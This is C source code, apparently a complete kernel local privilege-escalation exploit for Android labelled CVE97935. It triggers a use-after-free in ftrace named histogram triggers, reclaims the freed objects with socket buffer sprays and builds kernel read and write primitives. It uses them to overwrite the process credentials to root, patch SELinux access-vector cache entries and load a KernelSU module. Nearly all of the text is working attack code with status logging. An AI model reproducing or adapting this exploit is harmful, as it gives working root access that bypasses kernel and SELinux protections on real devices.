	if (enf_t2_write(H, hpair, hp_idx, fake_h,
			 cred_v + CRED_EUID_BLOCK, 0, 0) != 0)
		logmsg("[!] ENF euid block reload failed\n");
	{
		int ok = 0;

		for (int t = 0; t < 5 && !ok; t++) {
			if (getuid() == 0 && geteuid() == 0 &&
			    getgid() == 0 && getegid() == 0) {
				ok = 1;
				break;
			}
			logmsg("[*] ENF uid retry %d (uid=%u euid=%u)\n", t,
			       (unsigned)getuid(), (unsigned)geteuid());
			(void)enf_t2_write(H, hpair, hp_idx, fake_h,
					   cred_v + CRED_UID_BLOCK, 0, 0);
			(void)enf_t2_write(H, hpair, hp_idx, fake_h,
					   cred_v + CRED_EUID_BLOCK, 0, 0);
		}
		if (!ok) {
			logmsg("[-] ENF uid patch failed uid=%u euid=%u\n",
			       (unsigned)getuid(), (unsigned)geteuid());
			return park_if_live();
		}
	}
	logmsg("[+] ENF T2 cred fires: uid=%u euid=%u (SID still %u)\n",
	       (unsigned)getuid(), (unsigned)geteuid(), sid);

	/* 5) cleanup phase 1: close hist_vars, recover T2, unlink the lists */
	rc = cleanup_phase1(H, hpair, hp_idx, fake_h, named, D,
			    slide_global_trace);
	logmsg("[*] ENF cleanup phase1 rc=%d\n", rc);
	if (rc != 0) {
		g_t2_live = 1;
		return park_if_live();
	}
	/* kreads are safe again; T2 is still registered */

	/* 6) kread-verify the cred patch (re-fire any missing piece) */
	if (enf_cred_verify(H, hpair, hp_idx, fake_h, cred_v) != 0) {
		logmsg("[-] ENF cred verify failed\n");
		return park_if_live();
	}

	/* 7) patch both AVC nodes through T2 16-byte writes; the pair loop
	 * re-patches class 5 whenever the cache reclaimed it before class 4
	 * could be inserted */
	if (enf_avc_pair(avc_base, sid, H, hpair, hp_idx, fake_h,
			 neutral, &payload_neutral) != 0) {
		logmsg("[-] ENF avc: module-load nodes patch failed\n");
		return park_if_live();
	}

	/* 8) init_module() the in-memory KO; the nodes can be reclaimed at
	 * any moment, so on failure re-patch both and retry. */
	{
		int loaded = 0;
		long irc = -1;

		if (pin_cpu(g_helper_cpu) != 0)
			logmsg("[!] ENF pin helper CPU %d failed (continuing)\n",
			       g_helper_cpu);
		for (int attempt = 0; attempt < 10 && !loaded; attempt++) {
			irc = enf_init_module(ko, ko_len, params);
			if (irc == 0) {
				loaded = 1;
				break;
			}
			if (irc == -EEXIST && ksu_module_live("kernelsu")) {
				loaded = 1;
				break;
			}
			logmsg("[*] ENF init_module(ko) attempt %d rc=%ld\n",
			       attempt, irc);
			if (enf_avc_pair(avc_base, sid, H, hpair, hp_idx,
					 fake_h, neutral, &payload_neutral) != 0)
				logmsg("[!] ENF avc re-patch failed (attempt %d)\n",
				       attempt);
		}
		if (!loaded) {
			logmsg("[-] ENF init_module(ko) failed rc=%ld\n", irc);
			return park_if_live();
		}
	}
	{
		char cb2[128];
		int n = read_small("/proc/self/attr/current", cb2, sizeof cb2);

		if (n > 0) {
			char *nl = strchr(cb2, '\n');

			if (nl)
				*nl = 0;
		}
		logmsg("[+] ENF KSU loaded: uid=%u euid=%u live=%d ctx=%s\n",
		       (unsigned)getuid(), (unsigned)geteuid(),
		       ksu_module_live("kernelsu"), n > 0 ? cb2 : "?");
	}
	if (!ksu_module_live("kernelsu"))
		logmsg("[!] ENF kernelsu not present in /proc/modules\n");

	/* 8b) start cleanup_phase2 in parallel with crown/stage/userspace:
	 * KSU is loaded and we are in the ksu domain; no T2 writes remain. */
	pid_t cl_pid = -1;
	{
		cl_pid = fork();
		if (cl_pid == 0) {
			int syfd = open(TRACE_DIR "/events/synthetic/" SYNTH_NAME "/enable",
					O_WRONLY | O_CLOEXEC);
			int crc = cleanup_phase2(syfd);

			_exit(crc == 0 ? 0 : 1);
		}
		if (cl_pid < 0)
			logmsg("[!] ENF cleanup fork failed errno=%d (sync fallback)\n",
			       errno);
	}

	/* 9) crown check, ksud staging/label, userspace stage (ksu domain) */
	{
		int ck = klog_has("Crowning manager:");

		if (ck == 1) {
			logmsg("[+] ksu-crown: Crowned at load (klogctl)\n");
		} else {
			logmsg("[*] ksu-crown: klog check=%d, fallback set-enabled\n",
			       ck);
			(void)run_shell_logged("crown",
				"PATH=/system/bin:/system/xbin; "
				"/data/adb/ksud manager set-enabled true; echo SET_RC=$?; "
				"sleep 1; dmesg 2>/dev/null | grep 'Crowning manager:' | tail -1; "
				"cat /sys/fs/selinux/enforce");
		}
	}
	{
		int sr = ksu_stage_userspace(g_ksud_src);

		logmsg("[*] ENF stage ksud rc=%d\n", sr);
		if (sr == 0) {
			int lr = ksu_label_ksud("/data/adb/ksud");

			logmsg("[*] ENF label ksud rc=%d\n", lr);
		}
	}
	ksu_userspace_stage();
	{
		static const char *lnames[] = {
			"ksu-install.log", "ksu-features.log", "ksu-launch.log"
		};

		if (g_out_dir[0]) {
			char lp[640];

			for (size_t i = 0; i < 3; i++) {
				snprintf(lp, sizeof lp, "%s/%s", g_out_dir,
					 lnames[i]);
				(void)chmod(lp, 0644);
			}
		}
	}
	logmsg("[+] CVE97935_RESULT result=ROOT uid=%u euid=%u slide=0x%llx\n",
	       (unsigned)getuid(), (unsigned)geteuid(),
	       (unsigned long long)g_slide);
	{
		int u0 = (int)getuid(), e0 = (int)geteuid();
		char pb[128];
		int pn = snprintf(pb, sizeof pb,
				  "PROOF uid=%d euid=%d pid=%d\n",
				  u0, e0, (int)getpid());

		if (g_proof_fd >= 0)
			(void)!write(g_proof_fd, pb, (size_t)pn);
		(void)!write(2, pb, (size_t)pn);
	}

	/* 10) cleanup phase 2 as ksu domain (T2 still registered, no T2
	 * writes left): normally the parallel child started after the KSU
	 * load has already finished; fall back to synchronous if fork failed. */
	if (cl_pid > 0) {
		int st = 0;

		if (waitpid(cl_pid, &st, 0) != cl_pid) {
			logmsg("[!] ENF cleanup waitpid failed errno=%d\n", errno);
			rc = -1;
		} else if (WIFEXITED(st) && WEXITSTATUS(st) == 0) {
			rc = 0;
		} else {
			logmsg("[!] ENF cleanup child status=0x%x\n", st);
			rc = -1;
		}
		logmsg("[*] ENF cleanup phase2 rc=%d (parallel)\n", rc);
	} else {
		int syfd = open(TRACE_DIR "/events/synthetic/" SYNTH_NAME "/enable",
				O_WRONLY | O_CLOEXEC);

		rc = cleanup_phase2(syfd);
		logmsg("[*] ENF cleanup phase2 rc=%d\n", rc);
	}
	if (rc != 0) {
		g_t2_live = 1;
		return park_if_live();
	}
	g_t2_live = 0;

	/* 11) final state audit */
	{
		char tb[2048], sb[1024];
		int tn = read_small(TRIGGER_PATH, tb, sizeof tb);
		int sn = read_small(SYNTH_PATH, sb, sizeof sb);
		int hist_left = (tn > 0 && strstr(tb, "hist:")) ? 1 : 0;
		int synth_left = (sn > 0 && strstr(sb, SYNTH_NAME)) ? 1 : 0;
		int enf = read_int_file("/sys/fs/selinux/enforce");

		logmsg("[+] FINAL STATE enforce=%d tracing_on=%d hist_left=%d synth_left=%d\n",
		       enf, read_int_file(TRACING_ON), hist_left, synth_left);
		if (hist_left || synth_left || enf != 1)
			logmsg("[!] FINAL STATE not clean (enforce=%d hist=%d synth=%d)\n",
			       enf, hist_left, synth_left);
	}
	logmsg("[+] exit clean (enforcing never flipped, no init_cred swap)\n");
	return 0;
}

/* --avctest: read-only check that the shipped avc_hash() matches the slot a
 * live avc_node is actually linked in.  Scans the first AVC_SLOTS buckets,
 * follows up to 2 hlist hops per bucket and compares avc_bucket() with the
 * bucket index.  No kernel writes. */
static int avc_selftest(void)
{
	uint64_t avc_base = LINK_SELINUX_AVC + g_slide;
	int seen = 0, ok = 0, bad = 0;

	logmsg("[*] AVCTEST base=0x%llx slots=%u\n",
	       (unsigned long long)avc_base, AVC_SLOTS);
	for (uint32_t b = 0; b < AVC_SLOTS && seen < 12; b++) {
		uint64_t link = 0;

		if (kread_u64(avc_base + AVC_CACHE_OFF +
			      (uint64_t)b * 8, &link) != 0)
			continue;
		for (int hop = 0; hop < 2 && link && seen < 12; hop++) {
			uint64_t node = link - AVC_NODE_LIST_OFF;
			uint64_t q = 0, t = 0, next = 0;
			uint32_t ssid, tsid, tclass, want;

			if ((node >> 48) != 0xffff)
				break;
			if (kread_u64(node, &q) != 0 ||
			    kread_u64(node + 8, &t) != 0)
				break;
			ssid = (uint32_t)q;
			tsid = (uint32_t)(q >> 32);
			tclass = (uint32_t)(t & 0xffff);
			want = avc_bucket(ssid, tsid, tclass);
			seen++;
			if (want == b)
				ok++;
			else
				bad++;
			logmsg("[AVCTEST] bucket=%u hop=%d node=0x%llx ssid=%u tsid=%u tclass=%u hash=%u %s\n",
			       b, hop, (unsigned long long)node, ssid, tsid,
			       tclass, want, want == b ? "OK" : "MISMATCH");
			if (kread_u64(node + AVC_NODE_LIST_OFF, &next) != 0)
				break;
			link = next;
		}
	}
	logmsg("[AVCTEST] seen=%d ok=%d bad=%d\n", seen, ok, bad);
	return (seen > 0 && bad == 0) ? 0 : 1;
}

/* --dryrun: exercise the enforcing pre-S1 fake H/D path, T2 registration,
 * one harmless T2 write (into the fake H payload at H+0x400), cleanup_phase1
 * and cleanup_phase2, without touching creds/AVC/KSU.  Safe to run on a
 * boot that already has root (e.g. verify the panic fix under su). */
static int enf_dryrun(uint64_t H, uint64_t D, uint64_t named,
		      int hpair[6][2], int hp_idx, uint8_t *fake_h,
		      uint64_t slide_global_trace)
{
	char cmd[256];
	int rc;

	(void)write_trig(READ_TRIGGER_RM);
	if (pin_cpu(g_cpu_b) != 0) {
		logmsg("[-] DRY pin CPU_B failed\n");
		return park_if_live();
	}
	snprintf(cmd, sizeof(cmd), T2_TRIGGER_FMT, g_tid);
	rc = write_trig(cmd);
	if (rc) {
		logmsg("[-] DRY T2 registration rc=%d (%s)\n", rc,
		       strerror(-rc));
		return park_if_live();
	}
	logmsg("[+] DRY T2 registered\n");
	/* harmless 16 B write into the unused tail of the fake D ctl_buf:
	 * fake H payload is rebuilt by every h_reload_nv, fake D is not */
	build_fake_h2(fake_h, H, D + 0x70, 0x1111222233334444ULL,
		      0x5555666677778888ULL);
	if (h_reload_nv(hpair, hp_idx, fake_h, 1) != 0) {
		logmsg("[-] DRY payload reload failed\n");
		return park_if_live();
	}
	fire_t2();
	logmsg("[*] DRY T2 fired (target D+0x70)\n");
	rc = cleanup_phase1(H, hpair, hp_idx, fake_h, named, D,
			    slide_global_trace);
	logmsg("[*] DRY cleanup phase1 rc=%d\n", rc);
	if (rc != 0)
		return park_if_live();
	{
		uint64_t v0 = 0, v1 = 0;

		if (kread_u64(D + 0x70, &v0) == 0 &&
		    kread_u64(D + 0x78, &v1) == 0 &&
		    v0 == 0x1111222233334444ULL &&
		    v1 == 0x5555666677778888ULL)
			logmsg("[+] DRY T2 write verified\n");
		else
			logmsg("[!] DRY T2 write mismatch (0x%llx/0x%llx)\n",
			       (unsigned long long)v0,
			       (unsigned long long)v1);
	}
	{
		int syfd = open(TRACE_DIR "/events/synthetic/" SYNTH_NAME "/enable",
				O_WRONLY | O_CLOEXEC);
		int crc;

		rc = cleanup_phase2(syfd);
		crc = rc;
		logmsg("[*] DRY cleanup phase2 rc=%d\n", crc);
		if (crc != 0)
			return park_if_live();
	}
	g_t2_live = 0;
	{
		char tb[2048], sb[1024];
		int tn = read_small(TRIGGER_PATH, tb, sizeof tb);
		int sn = read_small(SYNTH_PATH, sb, sizeof sb);
		int hist_left = (tn > 0 && strstr(tb, "hist:")) ? 1 : 0;
		int synth_left = (sn > 0 && strstr(sb, SYNTH_NAME)) ? 1 : 0;
		int enf = read_int_file("/sys/fs/selinux/enforce");

		logmsg("[+] DRY FINAL STATE enforce=%d tracing_on=%d hist_left=%d synth_left=%d\n",
		       enf, read_int_file(TRACING_ON), hist_left, synth_left);
	}
	logmsg("[+] DRY exit clean\n");
	return 0;
}

int main(int argc, char **argv)
{
	bool only_check = false, only_probe = false, s4test = false;
	bool histtest = false;
	bool avctest = false;
	bool preptest = false;
	uint64_t peek_addrs[16];
	int peek_n = 0, peek_len = 8;
	uint64_t named = 0, D = 0, H = 0, task = 0;
	uint64_t slide_init_cred, slide_init_pid_ns, slide_named, slide_selinux,
		 slide_global_trace;
	uint64_t q, sel_q = 0, cred_v = 0, real_cred_v = 0;
	uint64_t sel_q2 = 0;
	char comm_buf[16];
	struct utsname uts;
	uint8_t fake_d[124];
	uint8_t *fake_h;
	int hpair[6][2];
	int hp_idx = -1;
	int rc;
	uid_t orig_uid = getuid(), orig_euid = geteuid();

	setvbuf(stderr, NULL, _IONBF, 0);
	setvbuf(stdout, NULL, _IONBF, 0);
	trace_log_open();
	CPU_ZERO(&g_all_cpus);
	if (sched_getaffinity(0, sizeof(g_all_cpus), &g_all_cpus) != 0)
		for (int c = 0; c < 8; c++)
			CPU_SET(c, &g_all_cpus);

	for (int i = 1; i < argc; i++) {
		if (!strcmp(argv[i], "--check"))
			only_check = true;
		else if (!strcmp(argv[i], "--probe"))
			only_probe = true;
		else if (!strcmp(argv[i], "--s4test"))
			s4test = true;
		else if (!strcmp(argv[i], "--histtest"))
			histtest = true;
		else if (!strcmp(argv[i], "--peek") && i + 1 < argc) {
			if (peek_n < 16)
				peek_addrs[peek_n++] =
					strtoull(argv[++i], NULL, 0);
		} else if (!strcmp(argv[i], "--peek-len") && i + 1 < argc)
			peek_len = atoi(argv[++i]);
		else if (!strcmp(argv[i], "--verbose"))
			g_verbose++;
		else if (!strcmp(argv[i], "--enforcing"))
			g_enforcing = 1;
		else if (!strcmp(argv[i], "--dryrun")) {
			g_enforcing = 1;
			g_dryrun = 1;
		}
		else if (!strcmp(argv[i], "--avctest"))
			avctest = true;
		else if (!strcmp(argv[i], "--preptest"))
			preptest = true;
		else if (!strcmp(argv[i], "--bundle") && i + 1 < argc)
			g_bundle_dir = argv[++i];
		else if (!strcmp(argv[i], "--out") && i + 1 < argc)
			g_out_dir = argv[++i];
		else {
			usage();
			return 2;
		}
	}

	if (uname(&uts) != 0)
		FAIL("uname failed errno=%d", errno);
	logmsg("[*] release=%s\n", uts.release);
	if (strcmp(uts.release, TARGET_RELEASE) != 0)
		FAIL("unsupported kernel release: %s (want %s)", uts.release,
		     TARGET_RELEASE);

	{
		const char *e = getenv("CVE97935_CPU_A");
		const char *b = getenv("CVE97935_CPU_B");

		if (e && *e)
			g_cpu_a = atoi(e);
		if (b && *b)
			g_cpu_b = atoi(b);
	}
	{
		const char *en = getenv("CVE97935_ENFORCING");

		if (en && en[0] == '1')
			g_enforcing = 1;
	}
	logmsg("[*] mode=%s (selinux_state %s)\n",
	       g_enforcing ? "ENFORCING" : "legacy",
	       g_enforcing ? "untouched" : "flipped+restored");
	logmsg("[*] CPU_A=%d (freelist/fire) CPU_B=%d (trigger writes)\n",
	       g_cpu_a, g_cpu_b);
	if (g_cpu_a == g_cpu_b)
		FAIL("CPU_A must differ from CPU_B");
	{
		int hc = g_cpu_a;

		for (int c = CPU_SETSIZE - 1; c >= 0; c--) {
			if (CPU_ISSET(c, &g_all_cpus) && c != g_cpu_a &&
			    c != g_cpu_b) {
				hc = c;
				break;
			}
		}
		g_helper_cpu = hc;
	}
	logmsg("[*] helper CPU=%d (kopatch/dynload)\n", g_helper_cpu);

	g_tid = (int)syscall(SYS_gettid);
	prctl(PR_SET_NAME, "cve97935", 0, 0, 0);
	prctl(PR_SET_DUMPABLE, 1, 0, 0, 0);
	g_proof_fd = open("/data/local/tmp/cve97935/proof.txt",
			  O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0666);

	if (s4test) {
		uint8_t dummy[124];

		memset(dummy, 0, sizeof dummy);
		put64(dummy, 0, 124);
		put32(dummy, 8, 0x41414141);
		if (pin_cpu(g_cpu_a) != 0)
			FAIL("s4test pin failed");
		if (s4_setup() != 0)
			return 1;
		for (int i = 0; i < 2; i++) {
			int fr = s4_fire_one(i, dummy);

			logmsg("[*] s4test fire %d rc=%d\n", i, fr);
		}
		return 0;
	}

	/* pre-mapped arena for rss_stat kicks (no mmap after S1) */
	g_arena_size = 512U << 20;	/* 66 pages per kick: 512 MiB = ~1986 fires */
	g_arena = mmap(NULL, g_arena_size, PROT_READ | PROT_WRITE,
		       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (g_arena == MAP_FAILED)
		FAIL("arena mmap failed errno=%d", errno);
	g_arena_next = 0;

	if (pin_cpu(g_cpu_a) != 0)
		FAIL("pin CPU_A failed");
	g_raw_buf = malloc(64 * 1024);
	g_slide_buf = malloc(8U << 20);
	g_klog_buf = malloc(KLOG_BUF_SIZE);
	if (!g_raw_buf || !g_slide_buf || !g_klog_buf)
		FAIL("malloc raw buffers failed");
	logmsg("[*] pid=%d tid=%d\n", (int)getpid(), g_tid);

	g_slide = measure_slide();
	if (!g_slide || (g_slide & (TARGET_SLIDE_ALIGN - 1U)) ||
	    g_slide >= TARGET_SLIDE_MAX)
		FAIL("slide measurement failed (0x%llx)",
		     (unsigned long long)g_slide);
	logmsg("[+] SLIDE=0x%llx\n", (unsigned long long)g_slide);

	slide_init_cred = LINK_INIT_CRED + g_slide;
	slide_init_pid_ns = LINK_INIT_PID_NS + g_slide;
	slide_named = LINK_NAMED_TRIGGERS + g_slide;
	slide_selinux = LINK_SELINUX_STATE + g_slide;
	slide_global_trace = LINK_GLOBAL_TRACE + g_slide;
	named = slide_named;

	/* Slide sampling leaves kmem:kmem_cache_alloc enabled: the
	 * enable_event trigger's runtime clear of SOFT_DISABLED survives
	 * removal of the trigger.  Neutralise it with a disable_event trigger
	 * + one throwaway rss_stat kick so later trace pages only carry the
	 * rss_stat record and our synth record (tiny, at page start). */
	rc = write_trig("disable_event:kmem:kmem_cache_alloc\n");
	if (rc == 0 || rc == -EEXIST) {
		/* run the disable trigger once (tracing must be on for the
		 * reserve+triggers path when a hist trigger sets TRIGGER_COND) */
		trace_on();
		(void)touch_page();
		trace_off();
		trace_reset_buffer();
		logmsg("[+] kmem_cache_alloc silenced (disable_event trigger rc=%d)\n",
		       rc);
	} else {
		logmsg("[!] disable_event trigger rc=%d (%s)\n", rc,
		       strerror(-rc));
	}

	if (only_check)
		return 0;

	if (histtest) {
		char hc[256];
		int hr;

		snprintf(hc, sizeof(hc),
			 "hist:keys=common_pid:x=common_pid if common_pid == %d\n",
			 g_tid);
		hr = write_trig(hc);
		logmsg("[*] histtest add rc=%d\n", hr);
		if (hr == 0) {
			trace_on();
			(void)touch_page();
			trace_off();
			logmsg("[*] histtest fired ok\n");
			snprintf(hc, sizeof(hc),
				 "!hist:keys=common_pid:x=common_pid if common_pid == %d\n",
				 g_tid);
			hr = write_trig(hc);
			logmsg("[*] histtest del rc=%d\n", hr);
		}
		/* test 2: NAMED trigger with two vars + filter (real hist_data) */
		snprintf(hc, sizeof(hc),
			 "hist:name=htest:keys=common_pid:x0=common_pid:x1=common_pid if common_pid == %d\n",
			 g_tid);
		hr = write_trig(hc);
		logmsg("[*] histtest2 named add rc=%d\n", hr);
		if (hr == 0) {
			trace_on();
			(void)touch_page();
			trace_off();
			logmsg("[*] histtest2 named fired ok\n");
			snprintf(hc, sizeof(hc),
				 "!hist:name=htest:keys=common_pid:x0=common_pid:x1=common_pid if common_pid == %d\n",
				 g_tid);
			hr = write_trig(hc);
			logmsg("[*] histtest2 named del rc=%d\n", hr);
		}
		return 0;
	}

	if (setup_synth() != 0)
		return 1;

	if (avctest)
		return avc_selftest();

	if (preptest) {
		int tp[1][2];
		uint64_t t = 0, hv = 0;
		uint64_t cr[2] = { 0, 0 };
		int pr = 1;

		if (kread_find_task(slide_init_pid_ns, g_tid, &t) != 0) {
			logmsg("[-] preptest: task lookup failed\n");
			goto pt_cleanup;
		}
		if (kread_bytes(t + TASK_REAL_CRED, cr, 16) != 0) {
			logmsg("[-] preptest: cred read failed\n");
			goto pt_cleanup;
		}
		if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0,
			       tp[0]) != 0) {
			logmsg("[-] preptest: socketpair errno=%d\n", errno);
			goto pt_cleanup;
		}
		fake_h = malloc(FAKE_H_LEN);
		if (!fake_h)
			goto pt_cleanup;
		if (prepare_fake_h(t, tp, fake_h, cr[1] + CRED_CAP_PERMITTED,
				   CRED_CAP_FULL, CRED_CAP_FULL, &hv) != 0) {
			logmsg("[-] preptest: prepare_fake_h failed\n");
		} else {
			logmsg("[+] preptest: OK task=0x%llx cred=0x%llx H=0x%llx\n",
			       (unsigned long long)t,
			       (unsigned long long)cr[1],
			       (unsigned long long)hv);
			pr = 0;
			for (int k = 0; k < 3 && pr == 0; k++) {
				uint64_t w0 = 0x1122334455667788ULL + k;
				uint64_t w1 = 0x99aabbccddeeff00ULL + k;
				uint64_t g0 = 0, g1 = 0, gf = 0;

				build_fake_h2(fake_h, hv,
					      cr[1] + CRED_UID_BLOCK, w0, w1);
				if (h_reload_nv(tp, 0, fake_h, 1) != 0 ||
				    kread_u64(hv + 0x280 + HF_CONSTANT, &g0) != 0 ||
				    kread_u64(hv + 0x330 + HF_CONSTANT, &g1) != 0 ||
				    kread_u64(hv + 0, &gf) != 0 ||
				    g0 != w0 || g1 != w1 || gf != hv + 0x1d0) {
					logmsg("[-] preptest: reload %d unstable (g0=0x%llx g1=0x%llx f0=0x%llx)\n",
					       k, (unsigned long long)g0,
					       (unsigned long long)g1,
					       (unsigned long long)gf);
					pr = 1;
				} else {
					logmsg("[+] preptest: reload %d OK\n", k);
				}
			}
		}
 pt_cleanup:
		write_trig(READ_TRIGGER_RM);
		write_str(TRACING_ON, "0\n");
		write_trig("!disable_event:kmem:kmem_cache_alloc\n");
		write_trig("!enable_event:synthetic:" SYNTH_NAME "\n");
		write_trig("!enable_event:kmem:kmem_cache_alloc\n");
		{
			int sfd = open(TRACE_DIR "/events/synthetic/" SYNTH_NAME "/enable",
				       O_WRONLY | O_CLOEXEC);

			if (sfd >= 0) {
				(void)!write(sfd, "0\n", 2);
				close(sfd);
			}
		}
		write_str(SYNTH_PATH, "!" SYNTH_NAME "\n");
		{
			char tb[1024], sb[512];
			int tn = read_small(TRIGGER_PATH, tb, sizeof tb);
			int sn = read_small(SYNTH_PATH, sb, sizeof sb);
			logmsg("[*] preptest cleanup: hist_left=%d synth_left=%d\n",
			       (tn > 0 && strstr(tb, "hist:")) ? 1 : 0,
			       (sn > 0 && strstr(sb, SYNTH_NAME)) ? 1 : 0);
		}
		return pr;
	}

	if (peek_n) {
		for (int i = 0; i < peek_n; i++) {
			uint8_t pb[256];

			if (peek_len > (int)sizeof(pb))
				peek_len = sizeof(pb);
			if (kread_bytes(peek_addrs[i], pb, peek_len) == 0) {
				logmsg("[PEek] 0x%llx:", (unsigned long long)
				       peek_addrs[i]);
				for (int j = 0; j < peek_len; j++)
					logmsg(" %02x", pb[j]);
				logmsg("\n");
			} else {
				logmsg("[-] PEEK 0x%llx failed\n",
				       (unsigned long long)peek_addrs[i]);
			}
		}
		return 0;
	}

	if (only_probe)
		return probe_read_primitive() == 0 ? 0 : 1;

	if (g_bundle_dir) {
		if (!g_out_dir || !g_out_dir[0]) {
			logmsg("[-] --bundle needs --out DIR\n");
			return 1;
		}
		if (bundle_prep_start(g_bundle_dir, g_out_dir, g_slide) != 0)
			return 1;
	}

	/* pre-S1: S4 worker sockets/thread (threads wait until S4) */
	if (s4_setup() != 0)
		return 1;

	fake_h = malloc(FAKE_H_LEN);
	if (!fake_h)
		FAIL("malloc fake_h failed");
	/* pre-S1: 1600B dgram socketpairs for fake H (spray in case H is not
	 * the very first kmalloc-2k free chunk) + warm-up send/recv */
	memset(fake_h, 0x41, FAKE_H_LEN);
	for (int i = 0; i < 6; i++) {
		if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0,
			       hpair[i]) != 0)
			FAIL("socketpair pairH[%d] errno=%d", i, errno);
	}
	{
		int wp[2];

		if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0, wp) == 0) {
			(void)send(wp[0], fake_h, FAKE_H_LEN, 0);
			(void)recv(wp[1], g_raw_buf, 2048, 0);
			close(wp[0]);
			close(wp[1]);
		}
	}

	/*
	 * Enforcing path: do all pre-S1 kreads now (named_triggers is still
	 * clean and the list is empty), locate a controlled 1600 B skb buffer
	 * to act as fake H, and prebuild fake D.  Then worker 0 runs S1 on
	 * CPU_A and immediately sendmsg()s the 124 B fake D ctl_buf in the
	 * same thread, so the freed D chunk is reclaimed before any other
	 * CPU_A kmalloc-128 allocation can steal it.  No kread / trigger
	 * write happens while named_triggers points at the freed D.
	 */
	if (g_enforcing) {
		uint64_t eH = 0, eD = 0, nv[2] = { 0, 0 };
		uint64_t cr[2] = { 0, 0 };
		int dok = 0;

		logmsg("[*] ENF pre-S1: task lookup + controlled fake H\n");
		if (kread_find_task(slide_init_pid_ns, g_tid, &task) != 0) {
			logmsg("[-] ENF pre-S1 task lookup failed\n");
			return 1;
		}
		logmsg("[+] ENF pre-S1 task=0x%llx\n", (unsigned long long)task);
		if (kread_bytes(task + TASK_REAL_CRED, cr, 16) != 0 ||
		    !kptr_ok(cr[0]) || !kptr_ok(cr[1])) {
			logmsg("[-] ENF pre-S1 cred read failed\n");
			return 1;
		}
		real_cred_v = cr[0];
		cred_v = cr[1];
		/* enforcing never touches selinux_state: do not read it either
		 * (saves the multi-window kread; sel_q/sel_q2 stay legacy-only). */
		logmsg("[+] ENF pre-S1 real_cred=0x%llx cred=0x%llx\n",
		       (unsigned long long)real_cred_v,
		       (unsigned long long)cred_v);
		if (prepare_fake_h(task, hpair, fake_h,
				   cred_v + CRED_CAP_PERMITTED,
				   CRED_CAP_FULL, CRED_CAP_FULL, &eH) != 0) {
			logmsg("[-] ENF pre-S1 fake H prepare failed\n");
			return 1;
		}
		if (kread_bytes(named, nv, 16) != 0 ||
		    nv[0] != named || nv[1] != named) {
			logmsg("[-] ENF pre-S1 named_triggers not empty (0x%llx/0x%llx)\n",
			       (unsigned long long)nv[0],
			       (unsigned long long)nv[1]);
			return 1;
		}
		memset(fake_d, 0, sizeof fake_d);
		put64(fake_d, 0x00, 124);
		put32(fake_d, 0x08, 0x41414141);
		put32(fake_d, 0x0c, 0);
		put64(fake_d, ETD_PRIVATE_DATA, eH);
		put64(fake_d, ETD_NAME, eH + FAKE_H_NAME_OFF);
		put64(fake_d, ETD_NAMED_LIST, named);
		put64(fake_d, ETD_NAMED_LIST + 8, named);
		put64(fake_d, ETD_NAMED_DATA, 0);

		if (pin_cpu(g_cpu_b) != 0)
			FAIL("ENF pin CPU_B before S1 failed");
		g_t2_live = 1;
		g_s4[0].do_s1 = 1;
		rc = s4_fire_one(0, fake_d);
		logmsg("[*] ENF S1 worker rc=%d write_rc=%d\n", rc,
		       g_s4[0].s1_ret);
		for (int t = 0; t < g_s4_n && !dok; t++) {
			uint64_t hq = 0, pv = 0, nm = 0;
			uint32_t refv = 0;

			if (t > 0) {
				rc = s4_fire_one(t, fake_d);
				logmsg("[*] ENF D retry worker %d rc=%d\n",
				       t, rc);
			}
			if (rc != 0)
				continue;
			if (kread_u64(named, &hq) != 0 || !kptr_ok(hq)) {
				logmsg("[!] ENF verify: named head read failed\n");
				continue;
			}
			eD = hq - ETD_NAMED_LIST;
			if (!kptr_ok(eD))
				continue;
			if (kread_u32(eD + ETD_REF, &refv) == 0 &&
			    refv == 0x41414141u &&
			    kread_u64(eD + ETD_PRIVATE_DATA, &pv) == 0 &&
			    pv == eH &&
			    kread_bytes(eD + ETD_NAME, &nm, 8) == 0 &&
			    nm == eH + FAKE_H_NAME_OFF &&
			    kread_bytes(eD + ETD_NAMED_LIST, nv, 16) == 0 &&
			    nv[0] == named && nv[1] == named)
				dok = 1;
			else
				logmsg("[*] ENF verify: D=0x%llx not faked (rc=%d ref=0x%x)\n",
				       (unsigned long long)eD, rc, refv);
		}
		if (!dok) {
			logmsg("[-] ENF fake D reclaim failed\n");
			return park_if_live();
		}
		logmsg("[+] ENF fake D at 0x%llx (private_data=0x%llx name=0x%llx)\n",
		       (unsigned long long)eD, (unsigned long long)eH,
		       (unsigned long long)(eH + FAKE_H_NAME_OFF));
		D = eD;
		H = eH;
		hp_idx = 0;
		if (g_dryrun)
			return enf_dryrun(H, D, named, hpair, hp_idx,
					  fake_h, slide_global_trace);
		rc = enf_run(H, D, named, cred_v, hpair, hp_idx, fake_h,
			     slide_global_trace);
		return rc == 0 ? 0 : 1;
	}

	/* pin CPU_A for S1 so D/H land on CPU_A's kmalloc per-cpu freelists */
	rc = pin_cpu(g_cpu_a);
	if (rc)
		FAIL("pin CPU_A before S1 failed rc=%d", rc);

	/* ---- S1: named-trigger UAF (deterministic -EINVAL) ---- */
	trace_off();
	rc = write_trig(S1_UAF_TRIGGER);
	if (rc != -EINVAL && rc != 0) {
		/* write() returns -EINVAL via syscall error */
		logmsg("[!] S1 rc=%d (%s)\n", rc, strerror(-rc));
	}
	logmsg("[*] S1 trigger rc=%d (errno=%s)\n", rc,
	       rc == -EINVAL ? "EINVAL" : "?");
	if (rc == 0)
		logmsg("[!] S1 warning: expected -EINVAL, got success\n");
	/* D is now freed while still linked in named_triggers: never exit
	 * from here on (exiting frees the blocked-ctl/skb chunks too). */
	g_t2_live = 1;

	/* ---- S2: read D from named_triggers ---- */
	if (kread_u64(named, &q) != 0)
		FAIL("S2 kread named_triggers failed");
	D = q - ETD_NAMED_LIST;
	logmsg("[+] S2 named_triggers.next=0x%llx -> D=0x%llx\n",
	       (unsigned long long)q, (unsigned long long)D);
	if ((D >> 48) != 0xffff || (D & 7)) {
		logmsg("[-] FAIL: D not a plausible kernel pointer\n");
		return park_if_live();
	}

	/* ---- S3: read H = D->private_data ----
	 * H is a kmalloc-2k object (2048-aligned) so its low byte is 0 and
	 * the first kread window at D+0x30 would only be 4 bytes (strlen=1).
	 * Read bytes 1..7 at D+0x31 instead: one window recovers H>>8. */
